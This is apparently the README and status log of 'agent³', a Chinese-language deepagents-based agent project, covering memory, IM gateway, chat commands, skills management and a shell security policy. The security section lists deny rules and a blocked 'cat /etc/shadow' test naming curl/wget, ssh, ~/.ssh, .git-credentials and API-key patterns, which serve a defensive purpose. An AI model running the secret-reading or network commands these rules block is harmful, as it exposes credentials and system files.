# agent³

> 文档站：[`docs/`](docs/index.md)（`pip install mkdocs-material && mkdocs serve` 本地预览）

**agent³**（ASCII: `agent3`）是 Harness²（平方）× 一个 agent 的产物：用 Google 的递归 harness 优化器
去优化 LangChain **deepagents** 的内核 harness，再用自建评测集裁决它是否真的比 Hermes 更强。

```
agent³ = deepagents 0.7.x           内核（LangChain/LangGraph 栈）
       + Harness² 递归优化 harness    systemprompt / skills / subagents / scripts（文件树）
       + Hindsight                   长期记忆（local HTTP 服务 + PostgreSQL/pgvector）
       + octop-gateway（后接）        多平台 IM（MIT，10+ 平台）
       + 自建评测集                   唯一"更强"的口径（manifest + ledger）
```

## 状态（2026-12-30）

### 阶段 0 — 零成本链路（已跑通）
- `agent3 demo`：确定性 proposer + `ScriptedHarnessModel`，执行层是真的
  `deepagents.create_deep_agent` + `LocalShellBackend`；k=1 双模式 3 tasks / 0 failed / 21 次执行。
- base harness 三题 `105.25 / 35.50 / 42.10`（错），refined `85.15 / 20.25 / 34.00`（对）。
- 闭环判分对比（v0.73.3）：`agent3 demo` 直接打印并写入 `demo.json` 的 `score` —— 同一链路产出的
  base run 与选中 run 逐题判分，**base 0/6 → refined 6/6**（agg/seq 两模式 × 3 题），`test_bench_cli` 有断言。

### 阶段 1 — 真模型链路（已跑通，1 题实测）
- `agent3 run`：真模型（deepseek-flash）+ `LlmProposer`（deepagents agent 改 harness）。
- 1 题 k=1 parallel：4 次执行 + 3 次 proposer 会话 ≈ **¥1.34**（proposer ¥1.20 / executor ¥0.14）。
- 发现「天花板效应」：3 道 ledger demo 题对真模型太简单（base 也答对），测不出 harness 增益。

### 阶段 2 — 评测集 v1（auto-graded，简单版）
- `agent3 eval`：`evals/tasks/` 5 题（ledger-rules / rates-bugfix / intervals-bugfix / log-report /
  email-extract），每题 `check.py` 自动判分。
- 基线（deepseek-flash，base harness）：**5/5 全过**，258,762 tokens ≈ ¥0.29 → 目前是回归集，不是区分集
  （要 headroom 得再加難题）。

### 记忆层 — Hindsight（已接上，内嵌部署）
- 内嵌：`agent3` 进程按需拉起官方 `hindsight-api`（`infra/hindsight_embed.py`，无单独 systemd 服务），
  使用 Hindsight 自带 `pg0` 内嵌 PostgreSQL（数据在 `/data/hindsight/pg0`），监听 `http://127.0.0.1:18899`；
  `pg0` 不允许 root 运行，daemon 以系统用户 `hindsight` 运行；旧 systemd 服务 `agent3-hindsight.service` 已移除。
- LLM=deepseek-flash，embeddings=local ONNX（multilingual-e5-small，384 维，HF 缓存离线 `/data/hindsight/hf-cache`），
  reranker=hindsight-ai/hs-rerank-1（本地 CPU cross-encoder，缓存 `/data/hindsight/hf-cache`；可用
  `AGENT3_HINDSIGHT_RERANKER_PROVIDER=rrf` 切回纯 RRF）。需要显式用外部服务时设 `AGENT3_HINDSIGHT_URL`。
- 实测：retain（3665 in / 202 out tokens）→ recall 返回 4 条中文记忆；deepagents agent 调
  `memory_recall` 工具成功。
- 模块：`src/agent3/tools/memory.py`（recall_text / retain_text / reflect_text / make_memory_tools）；
  `agent3 memory recall|save|reflect "<text>" [--bank]`；`agent3 eval/run --memory-bank <bank>`
  会自动给 agent 加 `memory_recall` / `memory_save` 工具并注入使用说明。
- **记忆闭环**：`--memory-bank` 时默认在跑之前 `recall(prompt)` 注入系统提示词
  （`## Recalled long-term memory (Hindsight)`，`--no-prefetch` 可关），`--save-memory` 结束后把
  「Task/Answer」retain 回库；加 `agent3 ask "<prompt>" [--harness dir] [--memory-bank] [--save-memory]`
  一次性运行入口（实测 11,228 tokens ≈ ¥0.012 / 3.9s，agent 自动调 memory_recall + write_file）。

### 安全层 — 工具策略 / shell 守卫 / 工作区约束（已接上）
- `src/agent3/core/security.py`：`SecurityPolicy(mode, workspace, approver)` + `make_security_middleware()`
  （LangChain `AgentMiddleware.wrap_tool_call`，因为 deepagents 的 `FilesystemPermission` 不覆盖
  `execute` 且 `LocalShellBackend` 明说无沙箱）。
  - `standard`（`ask` 默认）：shell 命令先过 DENY 规则（rm -r/sudo/curl|wget/ssh/chmod/chown/磁盘/
    关机/systemctl/crontab/git push/kill/`~/.ssh`、`/etc/shadow`、`.git-credentials`、API key 字样…），
    再查绝对路径是否在工作区外（越界 → ask），再看命令首词白名单（ls/cat/grep/python3/pytest/…），
    其余 ask；ask 无 approver 即 deny（`--yes` 自动批准，TTY 下交互确认）。
  - `strict`：换 `FilesystemBackend`（无 execute 工具）+ 文件路径 `..` 检查。
  - `off`：旧行为（eval/run 默认 off 以保持历史基线可比）。
- 实测：`cat /etc/shadow` → `[OBSERVATION] Blocked by agent3 security policy: shell command blocked (secret path)`；
  `ls /etc` → `Blocked … references paths outside the workspace: /etc [rejected]`；`--security strict`
  → 工具列表里没有 execute（模型只能看到 ls/read_file/write_file/edit_file/delete/glob/grep/task）。
- 测试：`tests/test_security.py` 6 条（deny / ask / allow / strict / off / approver / events），
  `pytest -q tests` → 9 passed。

### CLI 会话 — `agent3 ask` / `agent3 chat`
- `ask`：一次性（`--harness --memory-bank --save-memory --security --yes`）。
- `chat`：多轮 REPL（`--session` 指定会话名，`--workspace` 持久工作区），斜杠命令
  `/help /cost /security /memory <q> /new /exit`；每轮把 user/assistant 追加到
  `transcript.jsonl`，退出写 `session.json`（turns/usage/cost/security_events）和 `trajectory.md`。
  默认 `--security standard`。
- 实测（deepseek-flash）：2 轮对话（"My project is called agent3…" → "What did I just say…?"）
  → 第 2 轮正确复述；usage 27,401 tokens ≈ ¥0.031；单轮 `2+2` 3,168 tokens ≈ ¥0.0032。

### 多平台 IM — `agent3 gateway`（octop-gateway 1.0.8，已接上）
- `src/agent3/channels/gateway.py`：`Agent3Processor` 实现 octop-gateway 的 `MessageProcessor`
  （async generator 产出 `MessageEvent`：typing → text → completed），每个 IM 会话（channel_id+subject_id）
  对应一个 agent³ 会话（独立 workspace + 历史 + transcript.jsonl/session.json）。
- 启动：`agent3 gateway --config gateway.yaml [--model --memory-bank --security --yes]`；
  配置文件见 `gateway.example.yaml`（`channels: [{type, id, tenant_id, config:{...}}]`，支持
  qq/telegram/weixin/feishu/dingtalk/wecom/slack/discord/whatsapp/xiaoyi/yuanbao/mqtt）。
- 本地干跑：`agent3 gateway --dry-run "hello"`（不连平台，造一条 InboundMessage 走完整 processor）。
- 实测：dry-run 返回模型回复；`tests/test_gateway.py` 用 FakeChannel + ChannelManager 验证
  入站 → processor → `_send_text` 投递（`echo:ping`）；`pytest -q tests` → **12 passed**。
  真平台连接需要各平台凭据（如 QQ app_id/token/secret），未配。

### 自我修改（self harness）— 让 agent 改「自己」
- 仓库自带 `self/`（`systemprompt.md` + `skills/self-modify/SKILL.md`，外加 skills 约定说明）；
  `agent3 gateway` 每个新会话把 `self/` 拷进 `workspace/`（`--self-dir` 可覆盖），workspace **就是**它的 harness。
- 每轮开始 `fingerprint_tree(workspace)`：变了就重建 agent（system prompt 重读 + skills 重载），**下一轮生效**。
- skills：workspace 有 `skills/<name>/SKILL.md` 时自动 `skills=["/skills"]`（deepagents SkillsMiddleware），
  实测模型列出 `self-modify`；实测 agent 用 `edit_file` 在 systemprompt.md 末尾加"结尾带 🚀"→ 下一轮真的带 🚀。
- 补安全策略：compound shell（`pwd; ls`）改为逐段判定（之前整串当命令名被误拒），`pip list/show/freeze` 免审批（install 仍需审批）。

### 聊天命令 P1 重开第三批：`/suggestions` `/reasoning` `/fast` `/rollback` `/moa`（v0.63.0）
- `/suggestions`（`/建议`）：自动化建议（`accept N|id` 采纳创建 cron 任务、`dismiss N|id` 忽略、`catalog` 加入内置起始建议、`clear` 清理已处理）；保存 `workspace/.agent3/suggestions.json`（0600）。
- `/reasoning [级别|off|status]`（`/推理`）：按会话写入 `reasoning.txt`（0600），provider 透传 `reasoning_effort`；需上游支持，不支持会被上游拒绝（可 off 关闭）。
- `/fast [on|off|status]`（`/加速`）：按会话写入 `fast.txt`（0600），provider 透传 `service_tier=priority`；同样需上游支持。
- `/rollback [检查点] [--all]`（`/回滚`）：每回合开始自动快照工作区（保留最近 10 个）；列表/恢复；默认跳过疑似手改文件，`--all` 强制覆盖并删除检查点外文件。
- `/moa <提示词>`（`/集成`）：Mixture of Agents——多个模型分别作答再汇总（模型来自 `AGENT3_MOA_MODELS=a,b` 或当前模型+回退模型，需至少两个不同模型）；多次模型调用并逐次计费，忙时拒绝。

### 聊天命令 P1 重开第二批：`/blueprint` + `/curator`（v0.62.0）
- `/blueprint <任务>`（`/蓝图`）：一次模型调用生成多步自动化蓝图 markdown（Goal/Trigger/Inputs/Steps/Tools/Validation/Failure/Risks），保存到工作区 `.agent3/blueprints/blueprint-<ts>.md`（0600）；只生成不执行，tokens 计入会话 usage 与 `blueprint` 事件。
- `/curator`（`/技能维护`）：`status` 显示技能数 + 生命周期统计（active/stale/archived/untracked、pinned/disabled/revoked）；`list` 列出技能；`check` 健康检查；`duplicates` 重复/同主题簇报告；`pin/unpin <name>` 固定豁免；`curate [apply] [--stale-days N] [--archive-days N]` 默认 dry-run，`apply` 归档超期技能；`restore <name>`；`list-archived`；`run` 触发一次自改进复盘（复用 `/refine`，一次模型调用）。

### 聊天命令 P1 重开补齐（v0.61.0）
按用户要求重开 P1 并修正 `/resume` 语义：
- `/resume`（`/召回`）：召回历史会话。列表展示分支快照（`/branch`）与归档对话（`messages.archive.jsonl`）；`/resume search <关键词>` 搜索；`/resume <分支名>` / `/resume #归档序号` 切换（先归档当前对话；回合运行中拒绝）。解除暂停改由 `/pause off`、`/unpause`、`/恢复` 承担。
- `/init [说明]`（`/初始化`）：扫描当前会话工作区文件，一次模型调用生成/更新 `AGENTS.md`（脱敏、0600、tokens 计入会话用量与 `init` 事件）。
- `/personality [名字|文本|none]`（`/人格`）：本会话人格覆盖写入 `workspace/PERSONALITY.md`（0600），由 identity_block 注入；支持工作区/SOUL 目录/`~/.agent3/personalities` 预设；`none` 清除；修改会触发 agent 重建。
- `/autoprune [on [天数]|off|status]`（`/自动清理`）：持久化 `gateway_runs/autoprune.json`（0600），下次网关启动按 `retention_days` 清理超期不活跃会话；不立即删除。
- `/discard`（`/丢弃`）：删除最近一条中断回合的 transcript 通知行（不重跑队列）。
- 剩余未做（后续批次）：`/curator /suggestions /blueprint /reasoning /fast /rollback /moa`。

### 聊天命令 P1 收口审计（v0.60.1）
P1 剩余 12 条逐条判定（均为 Hermes 专有子系统或与 agent3 架构冲突，判定不实现并留痕）：
- `/moa`：多模型混合集成（mixture-of-agents）；agent3 回合是单模型链路，无编排器；需新子系统。
- `/discard`：丢弃 Hermes 重启丢失的回合以便重跑队列；agent3 无持久回合队列（`/queue` 仅内存），中断回合已有 transcript 告知，无对象可丢。
- `/rollback`：依赖检查点存储；agent3 无 checkpoint 模块（此前已判定不实现）。
- `/curator`：后台技能维护（pin/archive/pause 等）；无 curator 子系统；自改进复盘 + `/reload skills` 已覆盖基础写/重载。
- `/suggestions`：自动化建议审阅（accept/dismiss）；无建议生成/存储子系统。
- `/blueprint`：多步自动化蓝图生成器；无对应子系统。
- `/init`：扫描仓库生成 AGENTS.md；agent3 会话跑 harness 树（SOUL/USER/systemprompt），运行时不消费 AGENTS.md，QQ 会话也未绑定仓库。
- `/personality`：Hermes 预设人格；agent3 身份固定在 SOUL.md（按设计不让优化器改写），无预设库。
- `/reasoning`：推理强度/展示开关；agent3 provider 层不传 reasoning_effort/thinking 参数，接了也是空转。
- `/fast`：OpenAI Priority Processing / Anthropic Fast Mode 等供应商加速档；agent3 provider 层无对应参数。
- `/autoprune`：运行期保留策略开关；`retention_days` 仅启动时配置生效，运行期切换 + 删除旧会话属破坏性操作，不暴露聊天开关。
- `/resume` 语义冲突已修正（v0.61.0）：`/resume` 改为**召回历史会话**（分支快照 / 归档对话；`/resume list|search|名字|#N`），解除暂停改走 `/pause off` 与 `/unpause`、`/恢复`。

### 聊天命令 P1 第十批：`/voice` 语音回复（v0.60.0）
- `/voice [on|off|tts|status]`（`/语音`）：按会话持久化 `sessions/<dir>/voice.txt`（0600），默认 `off`。
  - `on`/`enable` → `voice_only`：最终回复用 edge-tts 合成 MP3 语音发出（成功时不再发同文本）
  - `tts`/`all` → `all`：文字 + 语音都发
  - `off` → 纯文字；合成失败自动回退发文字（不丢回复，记日志）
- 零模型调用（edge-tts 免费、需网络）；回复中间产物在 `sessions/<dir>/tts/`；`MEDIA:` 附件逻辑保持不变。
- **已实现未验收**：本地合成（真实 edge-tts）+ `AudioContent` 构造已验证；QQ 实际音频投递待真实链路验收。

### 聊天命令 P1 第九批：`/review` 独立审查（v0.59.0）
- `/review [说明]`（`/审查`）：把最近最多 24 条 user/assistant 消息（跳过 tool/system 输出，单条截 1500 字、总预算 12000 字）交给**独立无上下文**的一次模型调用做审查（不携带主对话历史、不带工具、不写会话历史/工作区）；可追加审查重点说明。
- 回复：`🔍 独立审查（模型，无主对话上下文）+ findings + tokens/费用`；成本：多花一次模型调用（计入本会话 usage 与 ledger 的 review 事件）；失败回显错误不静默。

### 聊天命令 P1 第八批：`/branch` 会话分支快照（v0.58.0）
- QQ 单线程没有独立 thread 语义，`/branch`（`/分支`）实现为**本地分支快照**（`sessions/<dir>/branches/<name>.json`，0600，仅存消息/轮次/usage）：
  - `/branch [名字]` 或 `/branch save <名字>` 保存当前对话快照（缺省自动名 `branch-N`；兼容 `--here <名字>`）；对话为空时拒绝
  - `/branch list` 列出分支（消息数/轮数/时间）
  - `/branch use <名字>` 切换当前对话到该快照（先归档当前对话到 `messages.archive.jsonl`，重写 `messages.jsonl` 并恢复轮次/usage；回合运行中拒绝）
  - `/branch delete <名字>` 删除分支快照
- 零模型调用；分支名限 `[A-Za-z0-9][A-Za-z0-9_-]{0,31}`。

### 聊天命令 P1 第七批：`/bg` 后台会话（v0.57.0）
- `/bg <prompt>`（`/后台`）：在**独立后台会话**（key `<原会话>:bg-N`，独立目录/历史）运行一次提示词，不占用当前会话上下文；完成后把答案 push 回本聊天。异步执行，当前回合可继续；同一进程最多 3 个并发后台会话；失败也会回一条错误通知（不静默）。
- 成本边界：后台会话会正常调用模型并计入独立会话的 usage/ledger；进程重启会中断未完成的后台回合（与普通回合一样走 inflight 恢复）。

### 聊天命令 P1 第六批：`/reload skills`（v0.56.0）
- `/reload`（`/重载`）：当前只支持 `/reload skills`（别名 `/reload 技能`）——重新从工作区+用户技能库读取技能列表，丢弃当前会话缓存的 agent/prompt 快照（下一回合重建 skills middleware），并回报当前可见技能名（最多列 20 个）。零模型费用；不覆盖 agent 自己改过的技能文件（overlay 只补缺失文件）。
- 其他子命令（如 `mcp`）明确回「当前仅支持 skills」，不假装支持。

### 聊天命令 P1 第五批：`/footer` 运行页脚（v0.55.0）
- `/footer`（`/页脚`）：`/footer [on|off|status]`（不带参数切换），按会话持久化 `sessions/<dir>/footer.txt`（0600），默认关。
- 开启后每回合最终回复末尾追加一行：`🧭 模型 · 耗时 · 输入/输出 tokens · 本回合费用 · turn N · tools N`（零额外模型调用；只在最终回复追加，不进 tool-progress，也不写进历史消息）。

### 聊天命令 P1 第四批：`/kanban` 看板（v0.54.0）
- `/kanban`（`/看板`）把 v0.53.0 的工作区任务板接到聊天层（直接调用 `tools/kanban.py`，本地文件 `<workspace>/.agent3/kanban.json` 0600，零模型费用）：
  - `/kanban` 或 `/kanban list [status]`：计数 + 卡片列表（id/status/priority/标题/#tags）
  - `/kanban add <标题> [--priority high|normal|low] [--status …] [--tags a,b] [--assignee 名字]`
  - `/kanban show <id>`、`/kanban move <id> <status>`、`/kanban done <id>`、`/kanban comment <id> <内容>`
- 测试：`tests/test_chatops_extra.py` 增至 14 项。

### 聊天命令 P1 第三批：忙碌模式 `/busy`（v0.50.0）
- `/busy [steer|queue]`（`/忙时`）：控制「回合运行中收到普通消息」的行为。默认 `steer`（隐式中途纠正）；设为 `queue` 后，忙时普通消息改为进入队列（与 `/queue` 共用同一队列与容量上限 10 条），当前回复发完后自动顺序执行；显式 `/steer`、`/queue` 始终可用。
- 模式持久化到 `sessions/<dir>/busy.txt`（0600）；`TurnEngine.busy_mode/set_busy_mode`，别名 `排队/纠正/默认`。网关 `handle_steering_inbound` 前置判断，`queue` 模式下 ack「已排队（第 N 位）」。
- 测试：`tests/test_chatops_extra.py` 增至 13 项。

### 聊天命令 P1 第二批（v0.49.0）
- `/learn <描述>`（`/学习`）：把用户描述转成技能。`core/self_review.py::learn_from_text` 生成严格 JSON（create/patch，≤3 条）走同一校验/写入/审计（`self_review.jsonl` 记 `trigger: learn`，tokens 计入会话用量）；网关用 `asyncio.to_thread` 调用 `TurnEngine.learn_skill`；返回 `💾 Self-improvement review: …` 或「没有生成技能」。
- `/plan <任务>`（`/计划`）：`TurnEngine.plan_task` 调一次模型生成 markdown 实施计划（只写计划不执行），保存到会话工作区 `.agent3/plans/plan-<时间>.md`（0600）；回复给出保存路径、计划预览与 tokens；obs 记 `plan`/`plan_saved`。
- 测试：`tests/test_chatops_extra.py` 增至 12 项。

### 聊天命令 P1 首批（v0.48.0）
- `/refine`（`/提炼`）：立即触发一次自改进复盘（复用 `core/self_review.py`，与回合后复盘同一校验/写入/审计，写 `self_review.jsonl` 增加 `trigger: refine`，tokens 计入会话用量）；返回 `💾 Self-improvement review: …` 或「没有发现需要写入技能的新经验」；网关 pre-lock 用 `asyncio.to_thread` 执行避免阻塞事件循环。
- `/agents`（`/tasks`、`/任务`）：只读展示运行中回合（`TurnEngine.active_sessions()`）、cron 定时任务、待确认操作/待回答问题（来自网关上下文）。
- 兼容：`/pause off`（以及 `关/解除/恢复`）、`/unpause` 解除暂停；`/resume` 已改为召回历史会话（与 Hermes 语义一致）。
- 测试：`tests/test_chatops_extra.py` 增至 10 项。

### 聊天命令 P0 补齐（v0.47.0）
- 新增：`/help` `/version` `/context`(`/ctx`) `/title [标题|clear]` `/save [md|json] [文件名]` `/memory [查询]` `/approvals` `/undo [N]` `/retry` `/queue [内容|clear]` `/steer <修正>` `/btw <问题>`；`/compress` 作为 `/compact` 别名。
- 行为：`/undo` 归档并移除最近 N 个用户轮次（同步 turns 计数），被撤销文本记为 `/retry` 草稿；`/retry` 在空闲时把上一条用户消息原样重跑（忙碌时拒绝，不会被当成 steering）；`/queue` 在忙碌时排队（最多 10 条），当前回复发完后由 `_handle_message` 顺序执行并逐条回复；`/steer` 显式注入中途修正（忙碌时），空闲提示直接发送；`/btw` 走 `TurnEngine.side_question` 异步旁路调用（不写历史，token 计入会话用量/obs）；`/title` 落 `sessions/<dir>/title.txt`；`/save` 导出到 `sessions/<dir>/exports/`（0600，文件名白名单校验）；`/memory` 只读查询 Hindsight（bank 未配置给出提示）；`/approvals` 只读展示安全模式与免审批工具（历史复审走 CLI `agent3 approvals review`）。
- 测试：`tests/test_chatops_extra.py` 8 项；全量 602 passed。

### `/restart` 控制命令（v0.46.1）
- `channels/control.py` 新增 `RESTART_WORDS = ("/restart", "/重启")`；回复「已排队…」后由 gateway 在回复 push 完成后调用 `restart.flush_pending_restart()`（延迟由 `AGENT3_RESTART_DELAY`，默认 1.5s，`systemd-run --on-active` 或 detached shell 兜底）。
- 有回合在跑时拒绝（提示先等结束或 `/stop`），不会半路打断回复；`tests/test_restart.py` 加 2 项（解析/忙碌拒绝、pre-lock 先回执再 flush）。

### 回合后自改进复盘（self-improvement review，v0.46.0）
- 新增 `core/self_review.py`：成功回合结束后（`AGENT3_SELF_REVIEW=1` 或 `gateway --self-review`）用会话模型做一次只输出 JSON 的复盘，最多 3 条动作：`create`（新建技能）或 `patch`（对现有 SKILL.md 做唯一子串替换）。
- 校验：技能名 `^[a-z0-9][a-z0-9_-]{0,63}$`、frontmatter `name` 必须等于目录名、`description <= 60`、内容 ≤30k 且拒绝 `sk-/ghp_/AKIA/PRIVATE KEY` 类凭据；路径必须落在 `skills/` 内、拒绝符号链接；patch 的 `old_string` 必须在目标文件恰好出现一次，结果再整体校验。
- 落点：同时写当前会话 workspace 的 `skills/<name>/SKILL.md`（下一轮因指纹变化重建 agent 生效）和用户技能库 `~/.agent3/skills`（新技能对所有会话可见；内置技能的未来新会话需手动同步，已注明）。写 `sessions/<dir>/self_review.jsonl` 审计与 `obs self_review`，复盘 token 计入本轮 usage/cost。
- 提示：应用成功后在回复末尾追加 `💾 Self-improvement review: Skill 'x' patched · Skill 'y' created`；无动作不提示；复盘失败只记日志、不影响正常回复。
- 默认关闭（新能力默认不启用；生产用 systemd drop-in 给 ExecStart 加 `--self-review`，不写 env 文件以免被 doctor/测试加载泄漏）。
- **自动策展（默认关）**：网关事件循环内置可选 `_skill_curator_loop`（`AGENT3_SKILL_CURATOR=1` 才启动，间隔 `AGENT3_SKILL_CURATOR_INTERVAL_HOURS` 默认 168h），存在活跃回合时跳过，状态记录在用户库 `.curator_state.json`（0600）；`/curator pause|resume` 可暂停/恢复自动策展（手动 curate 不受影响）。
- **HTTP(S) registry tap**：`tap add https://host/registry.json`（HTTPS，localhost 可 HTTP；≤512KB/15s）读取 `{"skills":[{"name","description","tags","source","digest"?}]}` 索引；`hub search/install` 支持，`digest` 为技能摘要时安装前校验；registry 为只读源，`publish` 拒绝；远程条目不允许 `file://`。
- **重复簇决策记录**：`skills ignore-duplicates <names...> --note TEXT` 把人工确认“都保留”的簇写入 `.duplicate_ignores.json`（0600），`duplicates`/`consolidate` 默认不再报告（`--include-ignored` 可看全部）；`skills unignore-duplicates <names...>` 撤销。只记录决定，不删除技能，备份会包含该文件。
- **LLM 语义复核（按次付费，显式开启）**：`skills consolidate --llm [--include-ignored]` 把近似重复簇的 SKILL.md 摘录（总量上限 12000 字符）发给配置模型，要求只输出 `keep_both/merge/archive_one` 建议与理由；返回 tokens/费用，仍然只读、不改库。
- **合并建议（只读）**：`skills consolidate [--json]` 对近似重复簇打分推荐保留项（pinned 优先、使用次数、状态、support files、正文大小；接近并列或多 pinned 标 ambiguous），同时给出每个候选的描述/字节数/文件数/使用次数以及描述与正文相似度；`recommendation=keep_both` 表示相似度低疑似误判为重复，`review_merge` 才需人工核对合并；列出 `agent3 skills uninstall <name>` 候选命令但绝不自动执行。
- **上游变更检测**：`skills outdated [name]` 按 manifest 记录的远程/git 源临时拉取并比对摘要，报告 `outdated / current / local_modified / error`；`skills update <name>` 重装修复。本地目录源不联网，报 `unsupported`。
- **四层技能来源（对齐 Hermes）**：`skills.external_dirs` 只读共享目录；受信任项目根（`skills trust/untrust`，`<repo>/.agent3/skills` / `.hermes/skills` / `.agents/skills`）经 `skill_guard` 内容 hash 缓存扫描、`dangerous` 隔离且 fail-closed；优先级 project > user > builtin > external，工作区本地编辑永远保留。`skills list/inspect` 覆盖只读层，写操作只作用于用户库；`disable/enable` 对只读层与 builtin 写入 config `skills.disabled`（全层屏蔽）。`skills.create_dir` 作为用户库之后、external 之前的层（`install --target create`）；`skills.auto_load` 把指定技能全文注入每个新会话 prompt（12000 字预算，缺失/disabled 跳过）；`skills config [name on|off]` 提供非交互全层启停视图/切换。
- **内置技能 opt-out / 恢复**：`skills opt-out [--remove --yes]` / `opt-in [--sync]` 通过 `$AGENT3_HOME/.no-bundled-skills` 只保留必需内置（`self-modify`）；`--remove` 只删未修改工作区副本；`skills reset <builtin> [--restore --yes]` 重设 seed 基线或归档旧副本后从 `skills/` 恢复。
- **备份校验与恢复**：`skills verify-backup <archive>` 只读校验归档结构（拒绝路径穿越、隐藏路径、软硬链接、非普通文件、未知根文件、缺 SKILL.md；≤2000 文件/≤50MB，不解压）；`skills restore-backup <archive> [--apply] [--metadata]` 默认 dry-run；`--apply` 先自动备份当前库，现有同名技能移到 `.archive/pre-restore-<ts>/`（可恢复），备份外的新技能保留，恢复技能的 manifest 条目合并；`--metadata` 才覆盖 disabled/revoked/usage/curator/ignores 等元数据。
- **备份与报告**：`skills backup` 生成 0600 tar.gz（技能目录 + `.manifest/.disabled/.revoked/.usage/.curator_state/.curator.jsonl/.skill_ledger.jsonl`，排除 `.archive` 和符号链接）；`skills backups` 列出归档；`skills report [--json] [--output FILE]` 输出只读治理报告。
- **技能使用与生命周期**：内置插件 `skill_usage` 通过 `PostToolUse` 监听 `read_file` 读取 `skills/<name>/SKILL.md`，把 `used_count` / `last_used_at` / `state` 写入用户库 `.usage.json`（0600，flock）；`agent3 skills pin/unpin` 固定豁免；`agent3 skills curate` 默认 dry-run，`--apply` 时按 `stale_days`（默认 14 天未被读→stale）与 `archive_days`（默认 30 天→归档 `.archive/<name>-curator-<ts>/`），只归档不删除，可 `restore` 恢复，动作写 `.curator.jsonl`。
- **批量维护与重复排查**：`skills update --all` 按 manifest 源批量重装并汇总错误；`skills check` 报告 invalid/modified/unmanaged/source_missing/revoked；`skills duplicates` 只读输出近似重复簇（名称相似 / 同前缀+描述相似 / 共享词+描述相似）和同主题簇，便于人工合并归档，不自动删改。
- **技能源 tap / hub / 发布**：`agent3 skills tap add <dir|owner/repo|git-url>` 管理技能源（`$AGENT3_HOME/skill_taps.json`，0600）；`skills hub search` 在本地/git tap 中搜索；`skills hub install <tap>/<skill>` 安装（git tap 用浅克隆缓存，manifest 记录 git URL#subdir 供 update）；`skills publish <skill_dir> --tap <local-tap>` 发布到本地目录 tap；git tap 发布需 `--push`（浅克隆临时工作区→必要时 `skills/<name>`→提交→`git push`，`GIT_TERMINAL_PROMPT=0` 用环境凭据，无变更不提交；不执行源内容、校验树、拒绝符号链接）。
- **撤销名单与快照**：`agent3 skills revoke <name> --reason ...` 写入用户库 `.revoked.json`（0600）；被撤销技能拒绝安装/更新、工作区 overlay 跳过并移除 pristine 副本（agent 改过的副本保留）、自审拒绝创建、audit 告警；`unrevoke` 解除；`revoked` 列出。`skills snapshot export/import <file>` 导出/导入配置元数据（不含正文/凭据），import 按记录源重装并恢复 disabled/pinned 状态。
- **自动复盘护栏（对齐 Hermes 管理语义）**：create 前对全部已有技能（工作区 + 用户库）做同名/近似重复检查，命中直接跳过并要求走 `patch`；每天新建配额 `AGENT3_SKILL_DAILY_CREATES`（默认 3，0=只 patch）；行为/语气/通知类规则不建技能；create/patch 事件写入用户库 `.skill_ledger.jsonl`；review prompt 附带全部技能目录（名称+描述）而不是只带前若干全文。

### Web 工具 — `web_search` / `web_extract`（对标 Hermes 工具面）
- `src/agent3/tools/webtools.py`：`web_search(query, top_k)` 走百度千帆 AI Search MCP
  （`https://qianfan.baidubce.com/v2/ai_search/mcp`，tool `chatCompletions`；key 取 env 或 `~/.hermes/.env` 的
  `BAIDU_SEARCH_API_KEY`，不落库）；`web_extract(url)` httpx 抓取 + 内置 HTML→text（优先 `<article>`、去 script/style）。
  本机 DuckDuckGo 不可达（12s 超时），百度可用。
- `DeepAgentsSubstrate.build()` 默认 `web=True` 注入这两个工具，prompt 追加 `## Web access` 说明；
  `build_agent` 还追加 `## Current date`（Asia/Shanghai）——"今天/现在"类问题不用再搜。
- 实测（gateway dry-run，deepseek-flash）：问"用 web_search 查今天的科技新闻"→ 真调 web_search 返回 2026-12-30 环球网两条标题；
  15,537 tokens ≈ ¥0.0175；`pytest -q tests` → **16 passed**。

### 定时任务 — `agent3 cron`（对标 Hermes cron）
- `src/agent3/tools/cron.py`：JSON 存储（默认 `~/.agent3/cron.json`，chmod 600；`$AGENT3_CRON_FILE` 可改）。
  支持 `every 30m` / `daily 09:00`（Asia/Shanghai）/ `once 2026-12-31 09:00` / 5 段 cron `0 9 * * 1-5`。
- gateway 内跑 `_cron_loop`（15s 轮询，`store.refresh()` 发现外部改动）；到点 → 用原 session_key 跑一轮 agent →
  用 octop `channel.push_text(ChannelSubject, text)` 主动推回原会话（`⏰ 定时任务 <id>\n<回答>`）。
- agent 工具：`cron_add(schedule, prompt, label)` / `cron_list()` / `cron_remove(id)`（只对本会话可见）。
- CLI：`agent3 cron add "<schedule>" "<prompt>"` / `agent3 cron list` / `agent3 cron rm <id>`。
- 实测：agent 自己调用 `cron_add` 建了 `daily 09:00 提醒喝水`；测试任务 `every 30m` due 后日志
  `cron fire 25693457` → `cron 25693457 delivered=True`，QQ 收到推送；`pytest -q tests` → **23 passed**。

### 看/改自己的源码 + MCP 客户端
- **沙箱放宽**：`SecurityPolicy.extra_paths`（gateway 默认 `REPO_ROOT=/data/agent3`，`--allow-path` 可增删）——
  `execute` 里的 `cat/ls/grep/python …` 可直接读 `src/agent3/*.py`、`tests/`、`PLAN.md`（`/root/.hermes`、`/etc/*` 仍被禁）；
  `self/systemprompt.md` 写了「你的源码在 /data/agent3（用 execute 读）」。
  实测：问「/data/agent3/src/agent3/ 下有哪些 .py、gateway.py 多少行」→ 答 14 个 / 374 行（与 `wc -l` 一致）。
  注意源码改动要重启 gateway 才生效。
- **MCP 客户端** `src/agent3/tools/mcp.py`：`HttpMcpClient`（streamable HTTP，JSON-RPC 2.0；`initialize` → `tools/list` /
  `tools/call`；支持 JSON 与 SSE `data:` 解析；`Mcp-Session-Id` 自动带）；`baidu_search_client()` 指向百度千帆
  AI Search（`chatCompletions`），`web_search` 现在走它（不再内联原始 JSON-RPC）。
  实测：`list_tools()` → `[chatCompletions]`，`call_tool("chatCompletions", {...})` 返回 1.6k 字结果；
  `pytest -q tests` → **26 passed**。

### A2A v1.0 — `agent3 a2a`（Hermes 可调用，已实测）
- `src/agent3/channels/a2a.py`：`GET /.well-known/agent-card.json`（免鉴权发现）+ `POST /a2a`（JSON-RPC 2.0：
  `SendMessage`/`message/send`、`tasks/get`；Bearer token 来自 `--token`/`$AGENT3_A2A_TOKEN`/`~/.agent3/a2a_token`）。
  每个 `contextId` → 一个 agent³ 会话（`a2a:<contextId>`），同上下文多轮无状态续聊。
- 服务：原 systemd `agent3-a2a.service`（127.0.0.1:9910）已于 2026-12-31 移除，现在由 `agent3-gateway.service --a2a-port 9910 --a2a-yes` 内嵌挂载（见下文 v0.12.0）；Hermes 侧 `a2a_agents.agent3 = {url: http://127.0.0.1:9910, auth bearer}`。
